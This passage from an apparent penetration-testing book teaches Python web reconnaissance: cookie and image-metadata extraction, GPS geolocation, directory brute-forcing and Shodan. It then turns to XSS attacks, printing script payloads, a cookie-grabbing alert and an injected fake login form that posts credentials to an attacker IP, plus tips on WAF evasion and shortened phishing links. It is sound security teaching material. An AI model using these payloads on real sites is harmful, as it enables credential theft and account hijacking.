As we can see in *[Figure 8.11](#c08.xhtml_fig8_11),* the script has shown us all the links and herf’s on the web page.

# [Extracting Cookies](#toc.xhtml_s235a)

Web application cookies or sessions are important as it’s one of the steps to understand how the application handles the session management and what kind of web application firewall the web application is using, since we can identify many WAFs from web sessions like F5, WebKnight, and web security.

Also, there are many web application vulnerabilities related to session management, for instance, session fixation which is a type of attack that allows the attacker to hijack a valid user session. This type of attack finds the limitation of the way the web application manages the session ID. When the user authenticates him/herself it does not assign a new session ID which makes the attacker use the existent session ID and take over the account.

Also, another attack related to the session control mechanism handled by a session token is Session Hijacking. We all know that HTTP communication uses many different TCP connections, so the webserver uses a token that identifies every user connection, this token is sent by the webserver after the client browser conducts a successful client authentication. The token could be used in many different ways like URL, headers, and HTTP as a cookie. Sessions Hijacking is when the attacker can compromise the session token or predict valid session token to have unauthorized access to the webserver.

As we can see, using Python to identify how the session looks, is the first step if we want to test the vulnerabilities, so let’s create a simple script that extracts the session’s cookie:

![](images/Figure-8.12.jpg)

**Figure 8.12:** Requests Parsing Cookies

In *[Figure 8.12](#c08.xhtml_fig8_12)* we have imported the **`requests`** module. In line 3, we have used the session’s object which allows us to persist certain parameters across requests. It persists cookies across all the requests for the current sessions. From line 4 to 7, we observe the cookies before and after a request:

![](images/Figure-8.13.jpg)

**Figure 8.13:** Requests Parsing Cookies - Results

As we can see in *[Figure 8.13](#c08.xhtml_fig8_13),* we have run our script against DVWA, Mutillidae, and its grab session cookies:

![](images/Figure-8.14.jpg)

**Figure 8.14:** Requests Parsing ALL Cookies

In *[Figure 8.14](#c08.xhtml_fig8_14)* we imported the **`requests`** module. In line 3, we the target URL from the user. In line 5, we sent a get request to the target site. From line 7 to 13, we got the HTTP response cookies and then used a for loop to print each cookie value:

![](images/Figure-8.15.jpg)

**Figure 8.15:** Requests Parsing ALL Cookies - Results

As we can see in *[Figure 8.15](#c08.xhtml_fig8_15),* we have printed the cookie values of Facebook such as cookie domain, cookie name, and cookie value.

# [Extracting images and documents](#toc.xhtml_s236a)

Web applications expose sensitive information when they are misconfigured, that information is placed in many areas in the website, and that information has many forums like images and documents like Word, XLS, and PDF files which may expose technical or financial information. Information can be in the directories and page’s source code.

Attackers could use this information to leak sensitive data online and harm the company's reputation or make him/her understand the webserver and system type. Python can help us to find the type of information that will be efficient and time saving.

One of the main OSINT for red teamers, government agencies, digital forensics experts, and data analysis companies is image metadata. It is the information that can be found from images like camera type, date, and location information.

Some many online tools and services can expose metadata from images like **[http://fotoforensics.com/](http://fotoforensics.com/)** in which you can upload your own images or post the image link. But first, we need to extract all the images from the website before we extract the metadata from it. So, let’s create a Python script that can extract images from the webpage:

![](images/Figure-8.16.jpg)

**Figure 8.16:** Parsing ALL Images

As we can see in *[Figure 8.16](#c08.xhtml_fig8_16)*, we have imported the **`urllib.request`** module and imported **`BeautifulSoup`**, we have also imported (**`re`**) which is a module that provides regular expression matching operations. In line 5, we take the target website as input from the user. In line 6, we used the **`urlopen`** method to fetch the website.

In line 7, we used **`BeautifulSoup`** to pull the data out from HTML. From line 8 to line 10, we used the **`find_all()`** method to pull images from the page and print them. From line 13 to line 15, we can select any image file and download it using the **`urllib.request.urlretrieve`** method. When we execute our script, we will get the following results:

![](images/Figure-8.17.jpg)

**Figure 8.17:** Parsing ALL Images - Results

As we can see in *[Figure 8.17](#c08.xhtml_fig8_17),* we have targeted a website page that has some information and images for home decorations and we got the image links that exist on the target web page, then we selected an image link to download.

# [Images Metadata](#toc.xhtml_s237a)

After we got the images from the previous script in *[Figure 8.17](#c08.xhtml_fig8_17)*, we can do forensics on those images like extracting metadata information such as, device model, time, and date of image creation which are useful for forensic investigation.

One of the Python libraries that supports image opening, manipulating and saving different file formats is the **`PIL`** module, also known as **`Pillow`**. We also have the **`Image`** class which loads images from files and create new ones. For example:

**`from PIL import Image`**

**`ph = Image.open("301QjC.jpg")`**

**`ph.rotate(45).show()`**

This code opens our image from the hard disk and rotates it to 45 degrees and opens in an external viewer. There are many other functions like images sizing, processing, merging, and so on. So, we will use the **`PIL`** module to extract the image metadata:

![](images/Figure-8.18.jpg)

**Figure 8.18:** Image Metadata – Image Information

As we can see in *[Figure 8.18](#c08.xhtml_fig8_18),* we have imported the **`PIL`** module or **`Pillow`** and **`Image`** class. We also imported the **`TAGS`** module to be able to read the **`EXIF`** tag name strings and we imported the **`os`** module to read files from the hard disk. In line 6, we have imported the photo; in line 7, we read the photo using the **`open()`** function.

From line 9 to line 15, we used the **`getexif()`** method to make image metadata humanly readable and **`items()`** to return the results in a dictionary. When we extracted the script, we got the following results:

![](images/Figure-8.19.jpg)

**Figure 8.19:** Image Metadata – Extract Geolocation

As we can see in *[Figure 8.19](#c08.xhtml_fig8_19),* we have got the metadata of the image like data and time, camera type, and so on.

Also, images expose the geolocation in their metadata which can be very useful for the forensics investigation. So, let’s create a script that can expose the image location:

![](images/Figure-8.20.jpg)

**Figure 8.20:** Image Metadata – Extract Geolocation

In *[Figure 8.20](#c08.xhtml_fig8_20)* we have imported **`exifread`** which the Python library uses to extract the image’s metadata. In line 2, we open the JPG image we have downloaded using **`exifread.process_file`**. From line 4 to line 11, we have used the **`exifread`** tags like **`time`**, **`latitude`**, and **`longitude`** to extract the GPS coordinates. When we execute the image, we got the following results:

![](images/Figure-8.21.jpg)

**Figure 8.21:** Image Metadata – Extract Geolocation - Results

As we can see in *[Figure 8.21](#c08.xhtml_fig8_21),* we have got the image time which is 01/11/2008 and we have got the GPS coordinates i.e., **`latitude`** and **`longitude`**. Let us see where this location is:

![](images/Figure-8.22.jpg)

**Figure 8.22:** Geolocation – GPS Coordinates

As we can see in *[Figure 8.22](#c08.xhtml_fig8_22),* we have opened **[https://www.gps-coordinates.net/driving-directions](https://www.gps-coordinates.net/driving-directions)** and have entered the **`latitude`** and **`longitude`** and location being identified in Address: Antica strada vicinale della Pia, 58046 Gavorrano GR, Italy.

# [Hidden Web Directories](#toc.xhtml_s238a)

Finding a hidden web directory is one of the main initial methods the penetration tester will apply when he/she starts the web application assessment, that is because finding the hidden web directories can lead him to find sensitive files and folders like directory listing issues.

Also, directory listing on a web server may lead the attackers to compromise the webserver in many cases, if that directory holds configuration files of the webserver. Directory listing occurs by the misconfiguration or default configuration of the webserver.

One of the famous tools that find the hidden directories are **`Dirb`** or **`Dirbuster`** that exits on Kali Linux. It brute forces a web server based on wordlists:

![](images/Figure-8.23.jpg)

**Figure 8.23:** DIRB

As we can see in *[Figure 8.23](#c08.xhtml_fig8_23),* **`Dirb`** is scanning the DVWA to find any hidden directories using wordlists and it returns the response 200 or 403, 404, and so on. Let’s create a Python script that can find any hidden directories using wordlists:

![](images/Figure-8.24.jpg)

**Figure 8.24:** Script – Web Directory Scanner

As we can see in *[Figure 8.24](#c08.xhtml_fig8_24),* we have imported the **`requests`** module and **`fake_useragent`** module which creates a fake user agent as some websites resist the anti-crawl mechanism. And at last, we imported colorama for colored input.

In line 8, we have created a function called **`web_scanner`**. In line 9, we set the mentioned **`UserAgent`** and set it to the **`url`** variable and in line 10, we created a random user-agent by mentioning the **`url.random`** method. In lines 11 and 12, we take the target website we want to scan for the hidden directories and the wordlist we want to use.

From line 13 to line 14, we read the line in the wordlist. From line 15 to line 16, we used while true and combined the words that are inside the wordlist and the target website. In line 17, we use the GET method to send the combined variable which contains the website and the words inside the wordlist along with the user agent.

From line 18 to line 25, we used the if the condition so if the response returns 200 ok, we will print the matching word else if, it will put out 404 not found. When we execute the script, it will give us the following result:

![](images/Figure-8.25.jpg)

**Figure 8.25:** Script – Web Directory Scanner - Results

As we can see in *[Figure 8.25](#c08.xhtml_fig8_25),* we got different responses based on the wordlist we used, some were found 200 and others returned not found.

# [Scrapy Module](#toc.xhtml_s239a)

Scrapy is a popular Python module that applies an effective way to extract information from websites that can be used for analysis. Scrapy is a framework for crawling websites, process the data in any way we want, and store them in any preferred format or structure. The difference between BeautifulSoup and Scrapy is that BeautifulSoup is used on small scale like static HTML pages, but when it comes to web crawling, Scrapy can create spiders on a large scale scraper.

We can install Scrapy through the command: **`sudo pip3 install scrapy`** since scrapy is a framework. Let’s start a new project by using the command **`scrapy startproject new`**:

![](images/Figure-8.26.jpg)

**Figure 8.26:** Scrapy – New Project

As we can see in *[Figure 8.26](#c08.xhtml_fig8_26),* our new project contains the following elements:

![](images/Figure-8.27.jpg)

**Figure 8.27:** Scrapy – Project Elements

As we can see in *[Figure 8.27](#c08.xhtml_fig8_27),* our project consists of many elements but the most important element is the spider in which all spiders are stored. Now let’s create our first spider by typing the following command: **`Scrapy genspider hacker www.hackerone.com`**:

![](images/Figure-8.28.jpg)

**Figure 8.28:** Scrapy – Project Elements

As we can see in *[Figure 8.28](#c08.xhtml_fig8_28),* our spider has been generated and saved in the spider folder as a new **`.py`** file. We can run our spider through the Terminal by **`scrapy crawl hacker.`** We can run our spider by using the **`crawl`** command directly or the **`runspider`** command but requires the mentioned spider file location:

![](images/Figure-8.29.jpg)

**Figure 8.29:** Scrapy – Spider

We have imported the **`scrapy`** module and created a new class, the class we created has the following elements: the **`name`** variable which identifies the crawler. The **`start_urls`** variable has the URL that the crawler will start from. The **`parse`** method is used to process the page to extract the necessary content. When we extract the script, the result will look like the following:

![](images/Figure-8.30.jpg)

**Figure 8.30:** Scrapy – Spider - Results

As we can see in *[Figure 8.30](#c08.xhtml_fig8_30),* we have the output, however, it is a good idea that it gets familiar with the target website structure by looking at its HTML source, so you can filter the data output.

Scrapy has the option to export the data items in many different file formats like CSV, JSON, XML, and pickle. We can save our data through this command **`scrapy crawl hacker -o hacker.csv`**.

# [Conclusion](#toc.xhtml_s240a)

In this chapter, we started by learning about different HTTP methods and how to create scripts using the requests module to submit the HTTP methods to web applications. Then we moved to learn about the BeautifulSoup module and how to use it to parse URLs from web applications.

We also learned and practised how to use Python to extract cookies and sessions from the web applications and how to extract images and documents from the web applications that are useful for hackers in the reconnaissance phase.

We also learned how to use Python to extract image’s metadata information and extract geolocation from them. We also learned about how to scan the hidden web directories using a dictionary list and finally learned how to parse the URLs from the dynamic web pages using the Scrapy module.

In the next chapter, we move to the exploitation phase and we will learn how to use Python 3 to identify the different vulnerabilities in web applications like XSS, SQL, and so on.

# [Multiple Choice Questions](#toc.xhtml_s241a)

# [General Questions](#toc.xhtml_s242a)

1.  True or false: PATCH: It explains the communication options for the target.
2.  True or false: <b> It italicizes any text inside.

# [Programming Questions](#toc.xhtml_s243a)

1.  True or false: **`urllib.request`** allows us to open, create, or fetch the URL objects before making any requests.
2.  True or false: The **`BeautifulSoup`** module is a library that pulls data out of the HTML and XML files.
3.  True or false: The **`soup.find()`** method extracts the **`href`** that can be found inside the web page.
4.  True or false: (**`re`**) is a module that provides a regular expression of matching operations.
5.  True or False: The **`TAGS`** module can read the EXIF tag name strings.
6.  True or False: The (**`fake_useragent`**) module creates a fake user agent as some websites resist the anti-crawl mechanism.
7.  True or False: The Scrapy module is effective in extracting information from websites.

# [Answers](#toc.xhtml_s244a)

# [General Questions](#toc.xhtml_s245a)

1.  False
2.  False

# [Programming Challenge](#toc.xhtml_s246a)

1.  True
2.  True
3.  False
4.  True
5.  True
6.  True
7.  True

# [Programming Challenge](#toc.xhtml_s247a)

A data analyst wants to extract the prices of a certain product on Amazon for his research. Use the Scrapy module to extract only the prices on any Amazon product using different methods.

# [Further Readings](#toc.xhtml_s248a)

**Scrapy Documentation: [https://docs.scrapy.org/en/latest/](https://docs.scrapy.org/en/latest/)**

**Beautiful Soup Documentation: [https://www.crummy.com/software/BeautifulSoup/bs4/doc/](https://www.crummy.com/software/BeautifulSoup/bs4/doc/)**

**Requests Documentation: [https://requests.readthedocs.io/en/master/](https://requests.readthedocs.io/en/master/)**

# [CHAPTER 9](#toc.xhtml_c09)

# [Attack Web Application with Python](#toc.xhtml_c09)

In the previous chapter, we learned how to gather different information from web applications which are very useful and required in the smart OSNIT and reconnaissance phase.

In this chapter, we will continue learning how to gather information from Shodan, moving to web application exploitation, starting with cross-site trace, moving to cross-site scripting, and open redirect using Python 3 and we will also learn how to identify and bypass web application firewalls by creating a script that can encode the payloads. And finally, how to exploit the web logic vulnerabilities.

# [Structure](#toc.xhtml_s249a)

In this chapter, the following topics will be covered:

*   Information Gathering with Shodan
*   Identify Web Application Firewalls
*   Open Redirect with Python
*   Bypass Web Application Firewalls
*   Encoding Payload
*   Business Logic Vulnerabilities

# [Objective](#toc.xhtml_s250a)

By the end of this chapter, you will understand:

*   How Shodan works and how to collect information from it like domains, IP addresses, and banners.
*   Understand Cross-Site Trace and how to create a script to identify them in a web application.
*   how to identify the different **web application firewalls** (**WAFs**) using different tools and how to create a script to identify them.
*   cross-site scripting, their types and how to create a script that can verify the false positives.
*   The open redirect vulnerability and how to discover it by using python.
*   How to bypass firewalls and create a script that can encode the payload using different encoding methods.
*   The web logic vulnerabilities and how to identify and exploit them.

# [Information Gathering with Shodan](#toc.xhtml_s251a)

When a penetration tester starts an assessment for a company, the first thing he does is find sub-domains and the devices connected to the internet. One of the popular search engines that the penetration testers and attackers use is Shodan.

Shodan is a search engine like google but instead, it finds services that have a web interface, usually the invisible parts of the internet that users cannot see. Shodan can find (**`Servers`** - **`Printers`** - **`Webcams`** - **`Traffic lights`** - **`Security cameras`** - **`Control systems`**):

![](images/Figure-9.1.jpg)

**Figure 9.1:** Shodan Search Engine

Shodan works by an algorithm that can generate a random IPv4 address, collect a real-time list of connected devices online, query a supported port, and grab a service banner. So let us see a Python script that can use the Shodan API key and search for the domain of our choice:

![](images/Figure-9.2.jpg)

**Figure 9.2:** Python Use Shodan Search Engine API

First, we have imported the Shodan module that we can install from this link **[https://pypi.org/project/shodan/](https://pypi.org/project/shodan/).** We created a function name **`sho`**. In line 5, we have put the Shodan API key and the keywords that we want to search for. You can find the API key once you log in to your account through this link **[https://account.shodan.io/](https://account.shodan.io/)**.

From line 8 to line 11, we have mentioned the **`Shodan.search`** method on the API object that results in the form of a dictionary. From line 12 to line 15, we have used the for loop to print the numbers of results that we want and found through matches and print the banner and the IP. When we execute the script, it will give us the following results:

![](images/Figure-9.3.jpg)

**Figure 9.3:** Python Use Shodan Search Engine API - Results

As we can see in *[Figure 9.3](#c09.xhtml_fig9_3),* we have used NASA as a keyword to search for and it returned the banners and IPs that have been found.

As we can see in *[Figure 9.3](#c09.xhtml_fig9_3),* we got many IPs, but what if we are interested to know more information on the specific IP? You can use Shodan to get more information on a specific target:

![](images/Figure-9.4.jpg)

**Figure 9.4:** Shodan Enumerate a Target

As we can see in *[Figure 9.4](#c09.xhtml_fig9_4),* we have imported the Shodan module and created a new function **`host`**. We imported the Shodan API. In line 7, we have mentioned our target IP address and used **`Shodan.host`** to query about the IP. From line 8 till line 21, we simply print the kind of information we want to know:

![](images/Figure-9.5.jpg)

**Figure 9.5:** Shodan Enumerate a Target - Results

As we can see in *[Figure 9.5](#c09.xhtml_fig9_5),* when we execute our script it gives us the operating system and the organization name if it is available:

![](images/Figure-9.6.jpg)

**Figure 9.6:** Shodan Complete Code

In *[Figure 9.7](#c09.xhtml_fig9_7)* we have put two functions together with a nice interface, that can choose between them instead of using two scripts:

![](images/Figure-9.7.jpg)

**Figure 9.7:** Shodan Complete Code

# [Cross-Site Trace (XST)](#toc.xhtml_s252a)

**Cross-Site Trace** (**XST**) attack is involved in the use of the **Cross-Site Scripting** (**XSS**) and Trace HTTP method. As we have read before that if the **`TRACE`** method is enabled, the web server will respond to the request that is being sent using the **`TRACE`** method by echoing the response to the same request that was received.

Cross-site trace is risky as it leads to sensitive information disclosure such as authentication header or we can use the **`TRACE`** method to bypass the **`HttpOnly`** cookie flag on cookies. But in most modern web browsers it's no longer possible as the XMLHTTP request won't send a trace request.

Cross-Site trace is useful when the web application is vulnerable to XSS as the authentication cookie is sent in the HTTP TRACE requests even if the **`HttpOnly`** flag is there. So, let’s create a Python script that checks if the **`TRACE`** method is enabled on a target web server:

![](images/Figure-9.8.jpg)

**Figure 9.8:** Python Trace Method

As we can see in *[Figure 9.8](#c09.xhtml_fig9_8),* we imported **`urllib.request`** and **`urllib.error`** which defines the exception classes for the exceptions that are raised by **`urllib.request`**. We have created a function called **`trace`**. From line 7 to line 9, we have selected the target website.

In line 10, we used the **`urllib.request`** method with the target website and specified the method which is the **`TRACE`** method and the custom headers. In line 11, we used **`urlopen`** to fetch data. From line 12 to line 16, we used the **`if`** condition to print the status and reason if it’s enabled, otherwise, it will print not vulnerable:

![](images/Figure-9.9.jpg)

**Figure 9.9:** Python Trace Method-Results

As we can see in *[Figure 9.9](#c09.xhtml_fig9_9),* we executed the script on the vulnerable web server in which the **`TRACE`** method is enabled and again we executed the script on the webserver not vulnerable.

# [Identify Web Application Firewalls](#toc.xhtml_s253a)

WAF or web application firewall is a shield that helps to protect the web applications by monitoring and filtering HTTP traffic between the web application and the internet. Usually, WAF protects web applications from web attacks like file inclusion, SQL injection, cross-site scripting XSS, and other attacks. WAF is a protocol layer 7 in the OSI model, WAF does not help to protect from all types of attacks as WAF's are a part of many other defenses that the organization must apply.

Web application firewalls use many rules to distinguish between the malicious request and normal request, in other cases, they use the learning mode to add new rules automatically by learning the user behavior. Web application firewalls are operated by three operation modes - Positive Model or Whitelist Based, Negative Model or Blacklist Based, Hybrid Model, or a mix between the Blacklist & Whitelist Model.

Identification of WAF's come in many ways, as some web application firewalls add their cookies in the HTTP communication, other WAF's change the original response.

Header to confuse the attacker, other WAF's identify themselves inside the response and some WAF's respond with specific response codes.

For testing the coming scripts against WAF’s, we can install the **`ModSecurity`** firewall on our Apache server that is installed in the Kali Linux by typing the following command:

**`apt-get install libapache2-mod-security2`**

The second step is to configure **`ModSecurity`** as its engine needs rules to work, those rules decide how the communication is to be handled on the webserver. We can do this by running the command: **`sudo nano /etc/modsecurity/modsecurity.conf`**.

And change the value of **`SecRuleEngine`** from **`DetectionOnly`** to **`On`**.

After installation we can verify the **`ModSecuirty`** version by typing this command: **`apt-cache show libapache2-mod-security2`**:

![](images/Figure-9.10.jpg)

**Figure 9.10:** ModSecurity Verification

We can also verify **`ModSecurity`** on our Apache by running the WafW00f tool that identifies the web application firewalls by typing the following command:

`wafw00f http://192.168.1.45`

![](images/Figure-9.11.jpg)

**Figure 9.11:** ModSecurity Verification

As we can see in *[Figure 9.11](#c09.xhtml_fig9_11)*, we have scanned the Apache server and wafw00f identified that our server is behind WAF, based on receiving different responses that are (**`200`**) and (**`403`**).

# [Cross-Site Scripting (XSS)](#toc.xhtml_s254a)

There are two types of attacks, client-side attack and server-side attack. **Cross-Site Scripting** (**XSS**) is a client-side code injection attack. XSS is simply an attack that allows the attacker to execute malicious scripts usually JavaScript in a web browser of the target user by including the malicious script in a legitimate web page or application.

The attack happens when the target user visits the web page or application that executes the malicious code, we can say the web application is a host that executes the malicious code to the target user browser as the user thinks that the script comes from a trusted source. XSS is used at forums, web pages that allow comments, message boards, or URL parameters.

The malicious script can gain access to cookies, session tokens, and much other sensitive information which uses the vulnerable web application and makes the attacker gain access to the account of the user or become web application admin if he/she targets the admin user of the web site. The scripts can also rewrite the content of the HTML page.

XSS occurs when the web application does not validate the user input and it occurs when data enters the web application through an untrusted web request or data includes dynamic content being sent to the user without proper validation:

![](images/Figure-9.12.jpg)

**Figure 9.12:** Cross-Site Scripting - Explanation

There are three types of cross-site scripting:

*   **Reflected XSS**: It is the easiest type of cross-site scripting as it occurs when the application receives data in an HTTP request which holds the data that includes the response in a safe way, or in other words, the malicious payload comes from the current HTTP request. For example:

    **[https://vulnerable-site.com/info?id=site-is-good](https://vulnerable-site.com/info?id=site-is-good)**.

    **`<p>info: site is good.</p>`**

    The website in this case does not validate the user input; the attacker will abuse that and apply the following attack:

    **https://vulnerable-site.com/info?id=<script>doSomethingEvil();</script**

    **`<p>inof: <script>doSomethingEvil();</script>`**

    Once the target user clicks on that link, the attacker executes the malicious code in the user browser using the user session on the application and the malicious code can access any data the user has access to.

*   **Stored or Persistent XSS:** This occurs when the web application gets data from an untrusted source and includes that data in its HTTP responses in a dangerous way. The unsafe data can be submitted to the web application via HTTP requests like comments, chat rooms, customer orders, and blog posts. When a user visits the attacker’s profile page, the malicious code automatically executes in the context of their session. For example:

    The blog profile allows the users to submit to messages which are viewed by other users:

    **`<p>Here is my comment!</p>`**

    The application doesn't validate user input of the data, so the attacker can easily send a message that attacks other users:

    **`<p><script>doSomethingEvil();</script> </p>`**

*   **Dom XSS**: This occurs when the application holds some client-side JavaScript that processes the data from an untrusted source in a dangerous way, which occurs by writing the data back to the DOM. For example:

    **`results.innerHTML = Looking for: ' + search;`**

    **`var search = document.getElementById('search').value;`**

    **`var results = document.getElementById('results');`**

    The attacker can control the field's input and so he/she can craft a malicious value that makes their script execute like that.

    You searched for: **`<img src=1 onerror= doSomethingEvil/'>`**

There is much information we can learn more about cross-site scripting and how to prevent it from here: **[https://owasp.org/www-community/attacks/xss/](https://owasp.org/www-community/attacks/xss/)** and **[https://owasp.org/www-project-top-ten/2017/A7_2017-Cross-Site_Scripting_(XSS)](https://owasp.org/www-project-top-ten/2017/A7_2017-Cross-Site_Scripting_(XSS))**.

Let’s jump to the practical part. One of the main things, if you want to detect cross-site scripting, is to use either the manual way which types the payload in the suspected URL or any POST request, and if you receive a POP Box then it’s vulnerable or using a scanner to scan the application.

Using scanners is not the best way to detect XSS as most of the scanners nowadays produce many false positive vulnerabilities that occur because scanners use a matching algorithm to look for a pre-defined signature within an HTTP response, and that is not effective in alerting a vulnerability because a text in the HTTP response may alert a critical vulnerability that does not exist.

Also, the scanner can alert vulnerabilities based on reading the HTTP banners which can be wrong. For example, a scanner reads an HTTP banner of an application that has Apache 2.2 installed and based on that, it says this version is vulnerable to XSS but does exist? Maybe not because there is another Apache version installed that the scanner didn’t read and has fixed the previous security issues or the application has a strong web application firewall (WAF) that will not allow the execution of cross-site scripting payload and we can measure that on all types of vulnerabilities.

On the other hand, penetration testers try to exploit every vulnerability the scanner produces to verify if the vulnerability is existing or not which is time-consuming and the results will be based on how are the penetration tester skills and if knowledge is good not on the capabilities of the application vulnerability scanner. Unfortunately, the false positive will continue hopping in the future that will be decreased based on the developers' skills to change the scanner logic on verifying the vulnerabilities.

Many penetration testers have written many cross-site scripting scanners in Python and other programming languages so, you can easily find them on the internet but our coming Python script will verify the cross-site scripting vulnerability being produced from the scanners without the need of the browser and the POP-UP Box. Also, our script will have the ability to identify WAF and other features.

What the verification logic will look like? Well, since most of the web application firewalls will block the basic XSS payloads we will use the first method which is URL-Encoding to execute the payload. For example, (%22%3Cscript%3Ealert%28%27XSSYF%27%29%3C%2Fscript%3E).

Second, our verification logic looks for the same payload in the HTTP response but decoded, if it’s found then it will be verified if the target URL is vulnerable to XSS:

![](images/Figure-9.13.jpg)

**Figure 9.13:** Cross-Site Scripting – Verification Script 1

As we can see in *[Figure 9.13](#c09.xhtml_fig9_13),* we have imported the modules (**`urllib.request`**), (**`urllib.error`**), and (**`urllib.parse`**) for handling web requests and errors. We have imported the **`time`** module for the various time-related functions and imported **`re`** which provides regular expression matching operations. We imported **`sys`** which provides access to some variables used or maintained by the interpreter. We imported (**`gdshortener`**), this module can view stats on a shortened URLs and obtain reverse lookup on the URLs. **`custom`** is a custom module that we will talk about later. From line 19, we have created a function **`xss_attack`** as a dictionary to hold our XSS encoded and decoded payloads:

![](images/Figure-9.14.jpg)

**Figure 9.14:** Cross-Site Scripting – Verification Script 2

We created a function **`xxs2`** which has 1 input **`exploit`**. In line 35, we printed the host which is the suspected vulnerable link plus the payload that exists in the **`xss_attack`** dictionary. We used **`try`** to run our code and except to handle HTTP errors. From line 38 to line 40, we used the if condition to apply. When the host is not equal to 0, we open the target URL plus the payload and print the source length of the host only, source length of the host, and payload.

From line 42 to line 43, we have used a regular expression to execute and find the encoded payload using lowercase **`.lower()`**, if it is found, it will print that our URL is vulnerable which is the first verification.

From line 45 to line 61, we have used the **`urllib.error`** module which defines the exception classes for exceptions raised by **`urllib.request`**. In this part, the target URL combined with the XSS payload did not return the expected response, it will print that our host is not vulnerable.

We used **`urllib.error`** to identify possible WAF on the target host based on the response code, for example, response code 403 may indicate to **`ModSecurity`**, response code 999 indicates WebNight firewall and response code 419 may indicate F5 BIG IP being implemented, and so on:

![](images/Figure-9.15.jpg)

**Figure 9.15:** Cross-Site Scripting – Verification Script 3

As we can see in *[Figure 9.15](#c09.xhtml_fig9_15),* we put a nice design of our script. From line 85 to line 87, we took the suspected target URL and read it using the **`.read()`** method. From line 89 to line 94, we print the features menu which is XSS vulnerability confirmation and IP converter, and from line 96 to line 100\. we print the target server information along with the feature selection we want to use:

![](images/Figure-9.16.jpg)

**Figure 9.16:** Cross-Site Scripting – Verification Script 4

As we can see in *[Figure 9.16](#c09.xhtml_fig9_16),* we have created a new function **`ipconvert()`** which will allow us to convert any IP address to any format of our choice like HEX Lower, HEX Upper, HEX Addr, Dword Addr, and Octal Addr. Why IP converter? Because many web application filters and WAFs have rules to avoid the **`.` `DOT`** in the HTTP request. For example, if we want to use phishing in cross-site scripting to steal the credentials, the attacker will inject a payload with a message (please log in) so we need to send a request which looks like that:

**`http://localhost:81/DVWA/vulnerabilities/xss_r/?name=<h3> Please login to proceed</h3> <form action=http://192.168.1.45>Username:<br><input type="username" name="username"></br>Password:<br><input type="password" name="password"></br><br><input type="submit" value="Logon"></br>`**

If there is a filter that has the rule to avoid the **`.` `DOT`** the request, it will be blocked. From line 102 to line 103, we have imported **`binascii`** which is a module that contains methods to convert to binary and various other ASCII-encoded binary representations. And we imported **`struct`** which is a module that is used to convert the native Python data types like strings and numbers into a string of bytes and vice versa and socket module. In line 104, we took the IP as input from the user.

In line 106, we used **`struct.unpack`** to convert the IP address (a string) to decimal (Dword). In lines 107 and 108, we used (**`binascii.hexlify`**) to convert the IP to HEX lower and upper case. In lines 109 and 110, we converted the IP to Hex and added **`0X`** before every octet by using the split and join method, and in line 111, we converted the IP to the OCTAL address, and finally, we printed the results:

![](images/Figure-9.17.jpg)

**Figure 9.17:** Cross-Site Scripting – Verification Script 5

As we can see in *[Figure 9.17](#c09.xhtml_fig9_17),* we created another function **`XSSConfirm`** which will apply the second verification of XSS. In line 128 and line 134, we used **`time.sleep`** so we can control the time in seconds between every request we sent to avoid detection from the webserver. In line 131, we print the number of XSS payloads we have in **`xss_attack`** function. In line 139, we have created a class (**`custom_check()`**) that holds all our encoded and decoded XSS payloads that our script will use to verify the XSS vulnerability in the target URL by looking for them in the response:

In *[Figure 9.17](#c09.xhtml_fig9_17)* from line 140 to line 150, we are looking for the payload we have executed in the response, if it’s found then we print Confirmed Vulnerable. From line 151 to line 155, if the target URL is confirmed vulnerable, we used **`gdshortener`** to create and print a shortened URL plus the payload is ready to be sent for a phishing attack:

![](images/Figure-9.18.jpg)

**Figure 9.18:** Cross-Site Scripting – custom.py

As we can see in *[Figure 9.18](#c09.xhtml_fig9_18)* we have created another script which is (custom.py) which holds all XSS payloads that the script will use to look for them in the response, which works as a confirmation method after payload execution to make sure the URL Is vulnerable for XSS and not a false positive.

![](images/Figure-9.19.jpg)

**Figure 9.19:** Cross-Site Scripting – Verification Script 6

In *[Figure 9.19](#c09.xhtml_fig9_19)* we continue in case the vulnerability is confirmed and printing the shortened **`URL+payload.`** We execute a decoded payload **`(%3cscript%3ealert(document.cookie)%3c/script%3e`**) to grab cookies by using the **`http.cookiejar`** module. We have also used a custom header to look like the browser is grabbing the cookie. From line 170 to line 176, we print that the target URL is not vulnerable. In case our payload is not found in the response, it means that our second verification has failed:

![](images/Figure-9.20.jpg)

**Figure 9.20:** Cross-Site Scripting – Verification Script 7

In *[Figure 9.20](#c09.xhtml_fig9_20)* we used the if condition to print the choice menu. From line 186 to line 193, we have a choice if we want to save our target URL page code by using **`urllib.request.urlretrieve`**. From line 195 to line 205, we have the choice to print the page code in our Terminal. So let start to execute our script:

![](images/Figure-9.21.jpg)

**Figure 9.21:** XSS-game.appspot.com

We can test the script using XSS-game.appspot.com as it’s a good start to learn cross-site scripting and as we can see in *[Figure 9.21](#c09.xhtml_fig9_21),* we executed the XSS payload and a POP-UP message appeared:

![](images/Figure-9.22.jpg)

**Figure 9.22:** XSSYF – Part 1 Execution

As we can see in *[Figure 9.22](#c09.xhtml_fig9_22),* our menu has been printed and we entered the target URL and it printed the target server information:

![](images/Figure-9.23.jpg)

**Figure 9.23:** XSSYF – Part 2 Execution

As we can see in *[Figure 9.23](#c09.xhtml_fig9_23),* we have set the time to 1 second between every request and so it loads 12 payloads and we can add more payloads. The target URL has been executed along with our payload and it prints the content length before and after adding the payload. The target URL is vulnerable to XSS and once found the payload is in the response, it prints the confirmation (second verification), prints the shortened URL and finally, will print the cookie if they are found:

![](images/Figure-9.24.jpg)

**Figure 9.24:** XSSYF – Part 3 Execution

In *[Figure 9.24](#c09.xhtml_fig9_24)* we see that the script gives us the choice if we want to save and print the web page code:

![](images/Figure-9.25.jpg)

**Figure 9.25:** XSSYF – Part 4 Execution

In *[Figure 9.25](#c09.xhtml_fig9_25)* we have tested our script against our installed Apache which is behind our **`ModSecurity`** and again it prints the webserver information. Also, it executes the XSS payloads but is found that it is not vulnerable as it receives the code 403 in the response and detected that may be **`ModSecurity`** is installed on the target server:

![](images/Figure-9.26.jpg)

**Figure 9.26:** XSSYF – Part 5 Execution

As we can see in *[Figure 9.26](#c09.xhtml_fig9_26),* in the last part of our script, we have entered the IP address and it has converted the IP in different formats (Hex Lower and Upper case, Hex with (0x), Dword, and Octal).

# [Open Redirect with Python](#toc.xhtml_s255a)

One of the most common vulnerabilities being discovered by the penetration testers in a web application is an open redirect or invalidated redirects and forwards. This vulnerability is caused when a web application accepts untrusted input from the user that allows the web application to redirect the request to the URL which contained the untrusted input. The attacker modifies the untrusted input to a malicious website that can cause the attacker to launch a phishing scam or steal user credentials.

